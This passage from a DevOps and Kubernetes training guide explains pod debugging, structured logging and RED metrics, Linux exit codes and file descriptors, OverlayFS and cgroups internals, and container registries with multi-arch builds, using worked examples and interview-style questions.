# orders-api-6d8f7b9c4-k2p9m    0/1     CrashLoopBackOff   4 (45s ago)   3m

# 2. Read scheduling/pull/OOM events and Last State exit code
kubectl describe pod orders-api-6d8f7b9c4-k2p9m -n prod | tail -n 8
# Events:
#   Type     Reason     Age    Message
#   Normal   Scheduled  3m     Successfully assigned prod/orders-api-6d8f7b9c4-k2p9m to node-2
#   Normal   Pulled     2m     Container image "ghcr.io/acme/orders:1.4.3" already present
#   Warning  BackOff    45s    Back-off restarting failed container api

# 3. Read logs from the PREVIOUS crashed instance (not the empty restarting one)
kubectl logs orders-api-6d8f7b9c4-k2p9m -n prod --previous --tail=20
# RuntimeError: Missing required env var STRIPE_WEBHOOK_SECRET

# 4. Bypass Ingress/Service to test a single Pod directly from your laptop
kubectl port-forward pod/orders-api-6d8f7b9c4-k2p9m 8080:8000 -n prod
# Forwarding from 127.0.0.1:8080 -> 8000
```

#### When to Use It & How to Approach Problems with It

1. **Start with `kubectl get pods`.** The status tells you which of the failure states you are in.
2. **Pending or an image error?** Read the Events in `kubectl describe pod`.
3. **`CrashLoopBackOff`?** Run `kubectl logs --previous`. Exit 0 also loops if the main process simply ends.
4. **Running but users get 503?** Check readiness, endpoints, `targetPort` and the bind address. See [topic 12](#12-k8s-config-networking).

- **Strength — systematic, repeatable triage** Following `get pods` → `describe` → `logs --previous` → `get endpointslices` separates cluster bugs from app bugs in a few minutes.
- **Weakness — `kubectl logs` only keeps the current and one previous container** Once a Pod is deleted or restarted multiple times, local container logs are gone unless shipped to a central log store.

> **Warning**
>
> **Always pass `--previous` (`-p`) when checking logs of a `CrashLoopBackOff` Pod.** Without `-p`, `kubectl logs` often returns empty output because the container just restarted 1 second ago.

#### Getting a shell when the image has none

A small production image has no `sh`, no `curl`, and no `ps`, so `kubectl exec -it <pod> -- sh` fails. You do not need to rebuild it. `kubectl debug` adds a temporary **ephemeral container** with your own tools to the *running* Pod:

1. **`--target=<container>`** shares the process list of that container, so you see its processes and can read `/proc/1/root` (its file system).
2. **The network is shared anyway**, so `127.0.0.1:8000` in the debug container is the app. This is the fastest way to answer "does the app itself work?".
3. **The Pod is not restarted**, so the broken state is still there. An ephemeral container cannot be removed again; it disappears when the Pod is deleted.
4. **For a Pod that crashes at once**, make a copy with another command: `kubectl debug <pod> -it --copy-to=debug-copy --container=api -- sh`.
5. **For the node**: `kubectl debug node/<node> -it --image=busybox:1.37` gives you a Pod on that node with its file system under `/host`. This needs admin rights.

```bash
kubectl debug -it pod/orders-api-5ff67cf47f-87mds --image=busybox:1.37 --target=api
# Defaulting debug container name to debugger-95xd7.

# Now you are inside the debug container:
ps
# PID   USER     TIME  COMMAND
#     1 10001     0:01 python -m uvicorn src.main:app --host 0.0.0.0 --port 8000
#    23 root      0:00 sh
wget -qO- http://127.0.0.1:8000/health
# {"ok":true}
```

### Questions

1. A Pod is Running but 0/1 Ready and users get 503. Why?

A Pod shows `STATUS: Running`, `READY: 0/1`, and `RESTARTS: 0`. Users get `503 Service Unavailable`. What is happening and how do you confirm it?

#### 1. Check the Readiness Probe **Alive but not ready**

The container process is alive and not crashing (hence `Running` and `RESTARTS: 0`), so its liveness probe is passing — or not set. However, its **readiness probe is failing**, which keeps `READY` at `0/1` and removes the Pod from the Service's endpoints, so the Ingress or Gateway answers `503`. Confirm with `kubectl describe pod <name>` (look for `Warning Unhealthy Readiness probe failed`) and test the probe endpoint directly via `kubectl port-forward`.

```python
triage = {
    "Pending": "kubectl describe pod <pod>  # check FailedScheduling events",
    "ImagePullBackOff": "kubectl describe pod <pod>  # verify image tag & imagePullSecrets",
    "CrashLoopBackOff": "kubectl logs <pod> --previous  # inspect crash traceback",
    "Running (0/1 Ready)": "kubectl describe pod <pod>  # inspect Readiness probe failure",
}
print(triage["CrashLoopBackOff"])
# kubectl logs <pod> --previous  # inspect crash traceback
```

2. A program exits with code 0 yet is in `CrashLoopBackOff`. How?

A Pod is in `CrashLoopBackOff`. `kubectl logs --previous` shows three normal lines and no error. `kubectl describe pod` says `Last State: Terminated, Reason: Completed, Exit Code: 0`. How can a successful program be in a crash loop?

#### 1. Keep the Main Process Running **Exiting, not failing**

1. **The rule**: a Deployment always has `restartPolicy: Always`. It wants a process that never ends. When the process ends, even with exit code 0, the kubelet starts it again, and after a few rounds it waits longer and longer. `CrashLoopBackOff` means "keeps exiting", not "keeps failing".
2. **Typical causes**: the image's command is a script that finishes (a migration, a backup); the server was started in the background (`nginx` without `daemon off;`, `npm start &`) and the shell reached its last line; an interactive shell as `CMD` ends at once because it has no input.
3. **Fix**: if the work is *supposed* to end, use a Job or CronJob ([topic 23](#23-k8s-workloads)). If it is a server, start it in the foreground.
4. **Reading order for the exit code**: 0 → the process thinks it is finished; 1 → your app reports an error; 137 → killed; 127 or `StartError` → the command does not exist.

```bash
kubectl create deployment done --image=alpine:3.23 -- true
kubectl get pods -l app=done
# NAME                    READY   STATUS      RESTARTS      AGE
# done-6c5d8f7b9d-4kq2m   0/1     Completed   3 (33s ago)   48s
# (between two attempts the STATUS changes to CrashLoopBackOff)
```

> **Interactive animation:** `q-14-exit-zero-loop`

<a id="15-observability-basics"></a>

## 15. Observability Basics — Structured Logs, Metrics & Health

### Theory

- **Logs** `JSON to stdout` <!-- great -->
- **Metrics** `rate, errors, duration` <!-- great -->
- **Traces** `request path across services` <!-- good -->

Once your code runs inside ten ephemeral Pods behind a load balancer, `print("here 2")` and SSHing into servers stop working. **Observability** means instrumenting your application so you can ask *new* questions about why production is misbehaving without deploying a debug build. It rests on three complementary signals:

1. **Structured logs**: JSON lines written to `stdout` with consistent fields (`timestamp`, `level`, `service`, `request_id`, `user_id`, `duration_ms`) so log search engines can filter by key instead of fragile regexes.
2. **Metrics**: Cheap numeric counters and histograms aggregated over time — start with the **RED** method for every service: **R**ate (requests/sec), **E**rrors (failed requests/sec), and **D**uration (p50/p95/p99 latency).
3. **Traces**: A single `trace_id` propagated across HTTP headers (`traceparent`) so you can see how one slow user request spent time across API, auth, Postgres, and Redis.

> **Diagram:** `three-signals` — One Slow Request: Three Signals Answer Three Questions. Metrics show the alarm (p99 latency about 900 ms) → the trace shows Postgres takes most of the time → the logs with `request_id` `req_8f2a` show the cause.

> **Analogy** 🚗
>
> **Picture it — a car's dashboard vs its black box**
>
> **Metrics** are the dashboard gauges (speed, RPM, engine temp) — they tell you *something is wrong right now*. **Traces** are the route timeline showing which traffic light slowed you down. **Logs** are the mechanic's detailed fault codes explaining *why* cylinder 3 misfired.

> **Interactive animation:** `observability-pillars` — rendered by the page script in the HTML version.

**Code — every log line knows its request**

```javascript
import { AsyncLocalStorage } from "node:async_hooks";

const context = new AsyncLocalStorage();
const SECRET_KEYS = /^(password|authorization|token|card_number)$/i;

const log = (level, event, fields = {}) => {
  const safe = Object.fromEntries(
    Object.entries(fields).map(([k, v]) => [k, SECRET_KEYS.test(k) ? "[redacted]" : v]));
  console.log(JSON.stringify({ level, service: "orders-api", event, ...context.getStore(), ...safe }));
};

const saveOrder = async () => {
  await new Promise((r) => setTimeout(r, 5));
  log("INFO", "order_created", { order_id: 4201, duration_ms: 34 });   // nobody passed the request id
};

// One middleware sets the context once per request
context.run({ request_id: "req_8f2a" }, async () => {
  log("INFO", "login", { user: "u_17", password: "hunter2" });
  await saveOrder();
});
// {"level":"INFO","service":"orders-api","event":"login","request_id":"req_8f2a","user":"u_17","password":"[redacted]"}
// {"level":"INFO","service":"orders-api","event":"order_created","request_id":"req_8f2a","order_id":4201,"duration_ms":34}
```

```python
import json, time

def log_event(level, event, **fields):
    record = {
        "ts": "2026-12-08T10:15:00Z",
        "level": level,
        "service": "orders-api",
        "event": event,
        **fields,
    }
    print(json.dumps(record))

log_event("INFO", "order_created", request_id="req_8f2a", order_id=4201, duration_ms=34)
# {"ts": "2026-12-08T10:15:00Z", "level": "INFO", "service": "orders-api", "event": "order_created", "request_id": "req_8f2a", "order_id": 4201, "duration_ms": 34}
```

#### When to Use It & How to Approach Problems with It

1. **What should page you?** Alert on metrics: rate, errors and duration. Then read logs to explain the cause.
2. **Following one request across Pods?** Log JSON to stdout with a `request_id` in every line.
3. **Dashboards green but work is not done?** Watch the queue and the worker. RED on requests misses background jobs.
4. **Before you add a field or a label:** keep personal data out of logs and unbounded values out of metric labels.

- **Strength — searchable, low-noise debugging** A single `request_id` correlates every log line and trace span for a failing user request across all Pods.
- **Weakness — logging PII or high-cardinality metrics breaks budgets** Dumping raw credit cards, passwords, or full request bodies into logs is a security incident; attaching unbounded `user_id` labels to Prometheus metrics explodes memory.

> **Warning**
>
> **Never log secrets, Authorization headers, session tokens, or raw PII.** Logs are typically readable by every engineer on the team and stored for 30–90 days in third-party aggregators.

### Questions

1. Why alert on metrics, and when do you switch to logs?

Why do production teams alert on metrics rather than logs, and when do you switch from metrics to logs during an outage?

#### 1. Metrics to Page, Logs to Explain **Cheap, reliable thresholds**

Metrics are pre-aggregated numbers that are cheap to query every 15 seconds and mathematically reliable for thresholds (e.g., "5xx error rate > 1% for 5 minutes"). Logs are expensive to scan in real time and miss silent failures where nothing was logged. During an outage, **metrics** page you and tell you *which service and endpoint* degraded; **traces** show *which downstream call* failed; and **logs** give you the exact stack trace and `request_id` to fix the code.

```python
requests = [
    {"status": 200, "ms": 22},
    {"status": 200, "ms": 35},
    {"status": 500, "ms": 180},
    {"status": 200, "ms": 28},
]
total = len(requests)
errors = sum(1 for r in requests if r["status"] >= 500)
slowest = max(r["ms"] for r in requests)
print(f"Rate: {total} req, Errors: {errors}/{total} ({errors/total:.0%}), Max: {slowest}ms")
# Rate: 4 req, Errors: 1/4 (25%), Max: 180ms
```

2. Dashboards are green but e-mails never arrive. What do you add?

The error rate on your dashboard is 0.0%, request rate and latency look normal, and support has twenty tickets: "I paid but got no confirmation e-mail." How can all three RED metrics be fine, and what do you add?

#### 1. Watch the Queue and Worker **RED misses background work**

1. **RED measures the requests.** `POST /checkout` answered `200` quickly. The e-mail is sent later, by a worker that reads a queue. The worker is not part of any HTTP request, so its failures never touch the RED numbers.
2. **What to look at now**: the queue length and, better, the *age of the oldest message*. If the age grows, the worker is stuck or too slow. Then read the worker's logs with the order id from a ticket.
3. **What to add**: for every queue worker the same three questions with other names: messages processed per second, messages failed, and time from "message written" to "message done". Alert on the age, because it is what the customer feels.
4. **The deeper gap**: measure the business event itself. `orders_paid` and `confirmations_sent` should run in parallel; a growing difference between them finds bugs that no technical metric shows.

```yaml
groups:
  - name: checkout-email
    rules:
      - alert: ConfirmationEmailsDelayed
        expr: time() - min(queue_oldest_message_timestamp_seconds{queue="confirmation-email"}) > 300
        for: 5m
        labels:
          severity: page
        annotations:
          summary: "The oldest unsent confirmation e-mail is more than 5 minutes old"
          runbook: "https://wiki.acme.com/runbooks/confirmation-email"
```

> **Interactive animation:** `q-15-silent-queue`

<a id="16-basic-recap"></a>

## 16. Basic Recap

### Theory

You now have the complete everyday DevOps, Docker, and Kubernetes toolkit for an application developer. Here is the entire Basic track on one screen:

1. **Flow & Git (topics [1](#1-delivery-loop)–[3](#3-dependencies-lockfiles))**: Shrink batch sizes to improve the five DORA metrics together; use short-lived branches on `main`; commit lockfiles, install with `npm ci`, and wait a few days before you take a new dependency version; build one immutable artifact and promote its digest.
2. **Docker (topics [4](#4-containers)–[8](#8-docker-debugging))**: Containers are isolated Linux processes (namespaces + cgroups), not VMs. Order Dockerfile instructions from stable to volatile for fast layer caching; use multi-stage builds + `--mount=type=secret` for small, clean images; bind to `0.0.0.0`; persist data in named volumes; wire local dependencies in `compose.yaml` with healthchecks; use exec-form `CMD` *and* handle `SIGTERM`, because PID 1 ignores signals without a handler.
3. **Kubernetes (topics [9](#9-k8s-reconcile)–[12](#12-k8s-config-networking))**: Everything is desired state (`spec`) reconciled against actual state (`status`). Deploy stateless services with `Deployment` (`maxUnavailable: 0`); separate `/healthz` (liveness) from `/readyz` (readiness); set CPU requests and memory requests + limits (exceeding memory limit = `OOMKilled` Exit 137); inject config with ConfigMaps/Secrets; expose Pods with a `Service` plus a Gateway API route or an `Ingress`.
4. **Shipping & Debugging (topics [13](#13-ci-pipelines)–[15](#15-observability-basics))**: Keep CI fast and cached; debug failing Pods in order (`get pods` → `describe pod` → `logs --previous` → `get endpointslices` → `kubectl debug` or `port-forward`); emit structured JSON logs to `stdout` and track RED metrics.

**You can now:**

- Write a clean, cached, non-root, multi-stage `Dockerfile` and local `compose.yaml` for any backend service.
- Author a production-safe Kubernetes `Deployment`, `Service`, HTTP route, `ConfigMap`, and probes without guessing.
- Diagnose `Pending`, `ImagePullBackOff`, `CreateContainerConfigError`, `CrashLoopBackOff`, `OOMKilled`, and `502`/`503` errors systematically.

Ready to go deeper? **Advanced (Units 5–9)** opens the hood on Linux and container internals, production Kubernetes architecture, Terraform, GitOps, zero-downtime database migrations, OpenTelemetry, SLOs, and supply-chain security.

---

<a id="advanced"></a>

## Advanced

Everything a senior or staff developer needs to own production services end-to-end: Linux and container internals, deep Kubernetes networking and scaling, Terraform, GitOps, zero-downtime database migrations, OpenTelemetry, SLOs, incident response, and supply-chain security.

<a id="unit-5"></a>

## Unit 5 — Container & Linux Internals

What actually happens in the Linux kernel when a container boots, writes files, gets throttled, pushes to a registry, or runs hardened in production.

<a id="17-linux-foundations"></a>

## 17. Linux Foundations for Developers

### Theory

- **Exit codes** `0 = ok, 128+N = killed by signal N` <!-- great -->
- **Limits** `ulimit -n = open file descriptors` <!-- good -->
- **Inspection** `/proc/<pid>/` <!-- great -->

In [topic 4](#4-containers) you saw that a container is just a Linux process. Because production Linux servers and containers run on the exact same kernel primitives, four Linux concepts explain most "mysterious" production bugs: **exit codes**, **signals**, **file descriptors**, and **`/proc`**.

When a process dies from a signal `N`, shells and Kubernetes report exit code `128 + N`: `SIGTERM` (15) becomes `143`, `SIGKILL` (9) becomes `137`, and `SIGSEGV` (11) becomes `139`. Meanwhile, *everything* in Linux — regular files, sockets, pipes, epoll instances — consumes a **file descriptor (FD)**. If your HTTP client leaks connections and hits `EMFILE: Too many open files`, your service stops accepting new requests even with 90% free RAM and CPU.

> **Diagram:** `exit-137-two-causes` — Exit 137 Only Says SIGKILL: Check Who Sent It. Memory limit → kernel OOM killer (`OOMKilled: true`), or `SIGTERM` ignored for 30 s → kubelet (`OOMKilled: false`) → both send `SIGKILL` (9) → exit code 128 + 9 = 137.

> **Analogy** 🗂️
>
> **Picture it — a coat-check counter with numbered tickets**
>
> Every open file or TCP socket takes one numbered ticket (file descriptor) from your process's rack (`ulimit -n`). If you never return tickets by closing sockets, the rack runs empty and the host turns away every new guest at the door.

> **Interactive animation:** `fd-leak` — rendered by the page script in the HTML version.

#### Reading `/proc` and decoding exit codes

Every running process exposes its live kernel state under `/proc/<pid>/`: `cmdline` (exact startup args), `environ` (inherited env vars), `fd/` (every open socket/file), and `limits` (soft/hard resource caps).

```python
SIGNALS = {9: "SIGKILL (OOM or force kill)", 11: "SIGSEGV (segfault)", 15: "SIGTERM (graceful stop)"}

def decode_exit_code(code):
    if code == 0:
        return "Clean exit"
    if code > 128 and (code - 128) in SIGNALS:
        return f"Killed by signal {code - 128}: {SIGNALS[code - 128]}"
    return f"Application error (exit {code})"

for c in (0, 1, 137, 143):
    print(f"{c:>3} -> {decode_exit_code(c)}")
#   0 -> Clean exit
#   1 -> Application error (exit 1)
# 137 -> Killed by signal 9: SIGKILL (OOM or force kill)
# 143 -> Killed by signal 15: SIGTERM (graceful stop)
```

```bash
# Count open file descriptors for PID 1 inside a running container
ls /proc/1/fd | wc -l
# 42

# Check soft/hard open-file limits for a process
grep "Max open files" /proc/1/limits
# Max open files            1024                 524288               files
```

#### When to Use It & How to Approach Problems with It

1. **An exit code above 128?** Subtract 128 to get the signal: 137 is `SIGKILL`, 143 is `SIGTERM`.
2. **`Too many open files` with free CPU and RAM?** Count the entries in `/proc/<pid>/fd` and check `ulimit -n`.
3. **Disk full but `du` shows much less?** Look for deleted files that a process still holds open.
4. **Before you reboot:** read `/proc/<pid>/` first. A restart removes the evidence.

- **Strength — root-cause clarity without guessing** Knowing `137 = 128 + 9` and checking `/proc/<pid>/fd` turns vague "pod crashed" tickets into exact diagnoses in seconds.
- **Weakness — containers share host kernel tunables** Global `sysctl` limits (like `net.core.somaxconn` or `fs.inotify.max_user_watches`) are host-level; a noisy container can still exhaust host conntrack tables or inotify watches.

> **Interview**
>
> **What interviewers probe:** "A container exited with code 137 — was it definitely OOMKilled?" Not necessarily! Exit 137 simply means `SIGKILL` (128 + 9). It could be the OOM killer, *or* `kubelet` sending `SIGKILL` because the app ignored `SIGTERM` for 30 seconds. Always check `OOMKilled: true/false` in `kubectl describe pod`.

### Questions

1. A service hits "too many open files" at low CPU. Investigate it

Your Go microservice suddenly logs `accept tcp [::]:8080: accept4: too many open files` under peak load, while CPU is at 15% and RAM is at 30%. What caused it and how do you investigate?

#### 1. Inspect File Descriptor Usage **Per-process limit exhausted**

The service exhausted its per-process file descriptor limit (`RLIMIT_NOFILE`), usually because outbound HTTP responses weren't closed (`defer resp.Body.Close()`), a DB pool wasn't bounded, or `ulimit -n` was left at a tiny default like `1024`. Inspect `ls /proc/<pid>/fd | wc -l` and `ss -s` to see whether leaked sockets are stuck in `ESTABLISHED` or `CLOSE_WAIT`, fix the leak in app code, and verify the container's `nofile` limit.

This became more common with an upgrade: up to Docker 28, containers normally ran with a limit of about one million open files. Since Docker Engine 29 (containerd 2.1.5) they get the system default, a soft limit of `1024`. A service that needs thousands of connections must now ask for more, with `--ulimit nofile=65536:65536`, with `ulimits:` in Compose, or by raising its own soft limit at start (Go programs do this by themselves).

```javascript
// Linux: count the open files of this process and compare with its own limit
import { readdirSync, readFileSync } from "node:fs";

const fdUsage = () => {
  const open = readdirSync("/proc/self/fd").length;
  const soft = Number(readFileSync("/proc/self/limits", "utf8").match(/Max open files\s+(\d+)/)[1]);
  return { open, soft, alert: open / soft > 0.8 };
};

const { open, soft, alert } = fdUsage();
console.log(open < soft, alert);   // true false
// Export "open" and "soft" as two gauges: a line that only goes up is a leak
```

```python
open_fds, soft_limit = 980, 1024
pct = open_fds / soft_limit * 100
print(f"FD usage: {open_fds}/{soft_limit} ({pct:.1f}%) - alert={pct > 80}")
# FD usage: 980/1024 (95.7%) - alert=True
```

2. The disk is full but `du` finds only 40 GB. Recover the space

`df -h` says the disk is 100% full. You run `du -sh /*` and find only 40 GB of files on a 100 GB disk. Yesterday someone deleted a huge log file with `rm`. Where are the missing 60 GB, and how do you get them back without a reboot?

#### 1. Find Deleted Files Still Open **No reboot needed**

1. **A file name and its data are two things.** `rm` removes the name. The data stays as long as any process has the file open, because that process still holds a file descriptor.
2. **`du` walks through names**, so it does not see the file. **`df` asks the file system** how many blocks are in use, so it does.
3. **Find it**: look for `(deleted)` in `/proc/<pid>/fd`, or use `lsof +L1`.
4. **Get the space back**: restart the process, or empty the file through the descriptor with `: > /proc/<pid>/fd/<n>` when a restart must wait.
5. **Prevent it**: rotate with a tool that tells the process to reopen its log, or better, log to stdout ([topic 8](#8-docker-debugging)).

```bash
df -h /data | tail -1          # tmpfs   100.0M   60.0M   40.0M  60% /data
rm /data/app.log
df -h /data | tail -1          # tmpfs   100.0M   60.0M   40.0M  60% /data    nothing was freed
du -sh /data                   # 0       /data                               but no file is there
ls -l /proc/7/fd | grep deleted
# l-wx------  1 root  root  64 Dec 28 17:33 1 -> /data/app.log (deleted)
: > /proc/7/fd/1
df -h /data | tail -1          # tmpfs   100.0M       0  100.0M   0% /data
```

> **Interactive animation:** `q-17-deleted-open-file`

<a id="18-container-internals"></a>

## 18. Container Internals: OverlayFS, Namespaces & cgroups v2

### Theory

- **Filesystem** `OverlayFS (copy-on-write)` <!-- great -->
- **Isolation** `7 Linux namespaces` <!-- good -->
- **Throttling** `CFS quota in cgroups v2` <!-- ok -->

In [topic 4](#4-containers) and [topic 5](#5-images-dockerfile) we used the hotel-room and layer-cake mental models. Under the hood, three Linux kernel mechanisms actually implement a container:

1. **OverlayFS (`lowerdir` + `upperdir` → `merged`)**: Every image layer is a read-only `lowerdir`. Your container's writable layer is an empty `upperdir`. When you modify a file from an image layer, OverlayFS performs **copy-on-write (CoW)**: it copies the entire file into `upperdir` first, then edits the copy. Deleting a lower file writes a special **whiteout** marker in `upperdir` — which is why `rm` in a later Dockerfile layer never reclaims image bytes!
2. **Namespaces**: `pid` (process IDs), `mnt` (mount points), `net` (NICs, loopback, iptables), `uts` (hostname), `ipc` (shared memory), `user` (UID mapping), and `cgroup` (cgroup hierarchy view).
3. **cgroups v2**: Tracks CPU via `cpu.max` (`quota period`, e.g. `50000 100000` = 50 ms of CPU per 100 ms window) and memory via `memory.max` + `memory.current`. The older version 1 is on its way out: since Kubernetes 1.35 the kubelet refuses to start on a cgroup v1 node unless an administrator overrides it.

> **Diagram:** `overlay-layers` — Three read-only layers and one writable layer become one file system. `config.json` is copied up and changed; `archive.tar` is hidden by a whiteout but still takes 200 MB below.

> **Analogy** 🪟
>
> **Picture it — stacked overhead transparencies**
>
> Each read-only image layer is a printed transparency sheet. The container gets one blank sheet (`upperdir`) on top. To edit a diagram on a lower sheet, you trace it onto your top sheet and erase there; to hide a lower item, you stick opaque tape (a whiteout) over it without altering the sheet underneath.

> **Interactive animation:** `container-lifecycle` — rendered by the page script in the HTML version.

#### Why CPU limits cause unexpected tail latency

Suppose a 4-thread web server has a CPU limit of `500m` (`50 ms` per `100 ms` CFS period). If all 4 threads burst simultaneously, they burn through the entire `50 ms` quota in just `12.5 ms` of wall-clock time — and the kernel **freezes all 4 threads for the remaining `87.5 ms`** until the next period! That single pause turns a 15 ms p99 request into a 102 ms outlier.

> **Diagram:** `cfs-throttle` — Four threads burn 50 ms of quota in 12.5 ms and then wait 87.5 ms. Two periods of 100 ms drawn to scale: run 12.5 ms, frozen 87.5 ms, run again.

```python
# Simulate CFS CPU throttling on a multi-threaded burst
quota_ms = 50       # 500m CPU limit = 50ms per 100ms period
period_ms = 100
active_threads = 4

wall_ms_before_throttle = quota_ms / active_threads
frozen_ms = period_ms - wall_ms_before_throttle

print(f"Quota exhausted in: {wall_ms_before_throttle:.1f} ms")   # Quota exhausted in: 12.5 ms
print(f"Threads frozen for: {frozen_ms:.1f} ms")                 # Threads frozen for: 87.5 ms
```

```bash
# Inspect CPU throttling counters inside a cgroup v2 container
cat /sys/fs/cgroup/cpu.stat
# usage_usec 18429100
# nr_periods 420
# nr_throttled 98
# throttled_usec 4120000
```

#### When to Use It & How to Approach Problems with It

1. **The image stays big after `rm -rf`?** The file sits in a lower layer. Remove it in the same `RUN` step or never add it.
2. **OOMKilled while the heap looks small?** Count memory outside the heap too.
3. **High tail latency at low average CPU?** Suspect CPU limit throttling before you blame the code.
4. **Root inside the container is a risk?** Look at user namespaces, then harden the Pod as in [topic 21](#21-production-containers).

- **Strength — instant container startup and shared page cache** Because 20 containers from the same base image share the same read-only `lowerdir` files, Linux loads shared libraries into RAM only once.
- **Weakness — heavy writes inside OverlayFS are slow** Copy-on-write on large files (like SQLite or Postgres data files) inside the container filesystem causes severe write amplification; always put write-heavy data on a **volume** (which bypasses OverlayFS).

> **Interview**
>
> **What interviewers probe:** "Why does your app get CPU-throttled in Kubernetes even when Grafana shows average CPU usage at only 25% of its limit?" Because average CPU is measured over 15–60 seconds, while Linux CFS enforces CPU quotas over **100 ms slices**. Short multi-threaded bursts exhaust a 100 ms slice in milliseconds and get frozen for the rest of the slice.

#### User namespaces — root inside, nobody outside

The `user` namespace is the newest line of defence that application teams can switch on. Without it, UID 0 in the container is the real UID 0 on the node. With it, every Pod gets its own range of host user ids:

1. **How to use it**: set `hostUsers: false` in the Pod spec. The feature is stable since Kubernetes 1.36; it needs Linux nodes with a recent kernel and container runtime.
2. **What changes**: the process thinks it is root and can, for example, install packages in its own file system. On the node it is an unprivileged number such as `567148544`. If it escapes from the container, it owns nothing there.
3. **What it does not change**: the kernel is still shared, and network policies, secrets and service account tokens work as before. Use it together with the hardening rules in [topic 21](#21-production-containers), not instead of them.

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: build-worker
spec:
  hostUsers: false
  containers:
    - name: worker
      image: alpine:3.23
      command: ["sleep", "3600"]
```

```bash
kubectl exec build-worker -- cat /proc/self/uid_map
#          0  567148544      65536
# read it as: UID 0 inside = UID 567148544 on the node, for a range of 65536 ids
```

### Questions

1. Why does `rm -rf` in a later `RUN` step not shrink the image?

You run `rm -rf /tmp/huge-cache` in a new `RUN` step of your Dockerfile, yet the final image size does not decrease by a single byte. Explain why using OverlayFS.

#### 1. Trace the OverlayFS Whiteout **Bytes stay in lower layer**

Each `RUN` instruction commits a new read-only layer. In OverlayFS, removing a file that exists in a lower layer does not erase it from that lower layer; it creates a tiny whiteout entry (a `0/0` character device) in the upper layer that hides the file from the merged view. The bytes remain in the lower layer and are still pushed and pulled over the network.

```python
layers_mb = {"base": 80, "download_archive": 200, "rm_archive_whiteout": 0}
visible_disk_mb = 80
actual_image_mb = sum(layers_mb.values())
print(f"Visible: {visible_disk_mb} MB, Shipped: {actual_image_mb} MB")
# Visible: 80 MB, Shipped: 280 MB
```

> **Interactive animation:** `q-18-whiteout-layers`

2. Node.js is OOMKilled while its heap stays small. What uses memory?

A Node.js service has `limits.memory: 256Mi`. To be safe, the team starts it with `--max-old-space-size=200`. It is still `OOMKilled` twice a day, and there is no "JavaScript heap out of memory" message. The heap graph shows a constant 30 MB. What uses the memory?

#### 1. Count Memory Outside the Heap **Flag caps only V8 heap**

1. **The flag limits only the V8 heap**, the place for JavaScript objects. The kernel counts *all* memory of the container against `memory.max`.
2. **Outside the heap** there are: `Buffer` data (uploads, images, response bodies), native libraries (`sharp`, TLS), thread stacks, and files written to an `emptyDir` with `medium: Memory`.
3. **No error message** appears, because V8 never reached its limit. The kernel killed the process from outside: `SIGKILL`, exit 137.
4. **What to measure**: `process.memoryUsage()` and compare `rss` with `heapUsed`. If `external` or `arrayBuffers` grows, search for buffers that are kept in a list or a cache, or for streams that are read faster than they are written.
5. **A useful rule**: heap limit at about 50–70% of the container limit, and an alert on `container_memory_working_set_bytes` at 80%.

```bash
cat leak.js
# const keep = [];
# setInterval(() => {
#   keep.push(Buffer.alloc(8 * 1024 * 1024, 1));
#   const m = process.memoryUsage();
#   console.log("heapUsed", m.heapUsed >> 20, "external", m.external >> 20, "rss", m.rss >> 20);
# }, 30);
docker run --name leak --memory=256m -v ./leak.js:/leak.js node:26-alpine node --max-old-space-size=200 /leak.js
# ...
# heapUsed 4 external 234 rss 282
# heapUsed 4 external 242 rss 290
docker inspect leak --format 'exit={{.State.ExitCode}} oom={{.State.OOMKilled}}'
# exit=137 oom=true
```

<a id="19-registries-digests"></a>

## 19. Registries, Tags, Content Digests & Multi-Arch Builds

### Theory

- **Tag** `mutable pointer` <!-- ok -->
- **Digest** `immutable sha256:...` <!-- great -->
- **Multi-arch** `OCI image index (amd64 + arm64)` <!-- great -->

An OCI container image in a registry (GHCR, ECR, Docker Hub, Artifact Registry) is a content-addressed Merkle tree made of three objects: a **manifest** (JSON listing the config and layer digests), a **config blob** (env, entrypoint, arch), and compressed **layer blobs**. A **tag** like `:latest` or `:1.4` is just a *mutable pointer* that anyone with push permission can overwrite tomorrow. A **digest** (`@sha256:9f2c...`) is the cryptographic hash of the manifest — it can never silently change.

Modern developer laptops run `linux/arm64` (Apple Silicon), while many cloud clusters run `linux/amd64` (x86_64) or Graviton `linux/arm64`. Building with `docker buildx build --platform linux/amd64,linux/arm64 --push` publishes a single **OCI image index** (manifest list) so every laptop and cluster node automatically pulls its native architecture.

> **Diagram:** `tag-index-digests` — One Tag, One Index, and the Right Image for Each CPU. Tag `:1.4.2` (can be moved) → image index `sha256:7d3e…` → amd64 manifest `sha256:11aa…` or arm64 manifest `sha256:33bb…` → config and layers for that CPU.

> **Analogy** 🏷️
>
> **Picture it — a sticky note vs a fingerprint**
>
> A tag (`:v2` or `:latest`) is a sticky note on a folder — someone can move it to a different folder tomorrow. A digest (`@sha256:...`) is the fingerprint of the exact contents inside; if a single byte changes, the fingerprint no longer matches.

> **Interactive animation:** `registry-push` — rendered by the page script in the HTML version.

```bash
# Build and push a multi-arch image for both Apple Silicon and x86_64 servers
docker buildx build \
  --platform linux/amd64,linux/arm64 \
  -t ghcr.io/acme/api:1.4.2 \
  --push .
# => pushing manifest for ghcr.io/acme/api:1.4.2@sha256:7d3e9f... done

# Inspect the multi-arch OCI manifest index
docker buildx imagetools inspect ghcr.io/acme/api:1.4.2
# Name:      ghcr.io/acme/api:1.4.2
# MediaType: application/vnd.oci.image.index.v1+json
# Digest:    sha256:7d3e9f8c...
#
# Manifests:
#   Name:      ghcr.io/acme/api:1.4.2@sha256:11aa22...
#   MediaType: application/vnd.oci.image.manifest.v1+json
#   Platform:  linux/amd64
#
#   Name:      ghcr.io/acme/api:1.4.2@sha256:33bb44...
#   MediaType: application/vnd.oci.image.manifest.v1+json
#   Platform:  linux/arm64
```

#### When to Use It & How to Approach Problems with It

1. **Production must not change on its own?** Refer to images by `@sha256:` digest, not by tag.
2. **`exec format error` after a build on a Mac?** Build for the cluster's platform with `--platform`.
3. **Laptops and servers use different CPUs?** Publish one multi-arch image with `docker buildx build`.
4. **New nodes hit the pull rate limit?** Authenticate the pulls or use a mirror.

- **Strength — reproducible rollouts and cross-platform teams** Pinning production manifests to `@sha256:...` guarantees that a Pod scaling up at 3 AM pulls the *exact* same bytes as the Pods already running.
- **Weakness — cross-arch QEMU emulation is slow in CI** Building `arm64` on an `amd64` GitHub runner via QEMU can be 5–10x slower; for compiled languages (Go/Rust), cross-compile natively in the builder stage (`GOARCH=$TARGETARCH`, with `FROM --platform=$BUILDPLATFORM` on the builder line), or use native ARM runners (`runs-on: ubuntu-24.04-arm` on GitHub).

> **Warning**
>
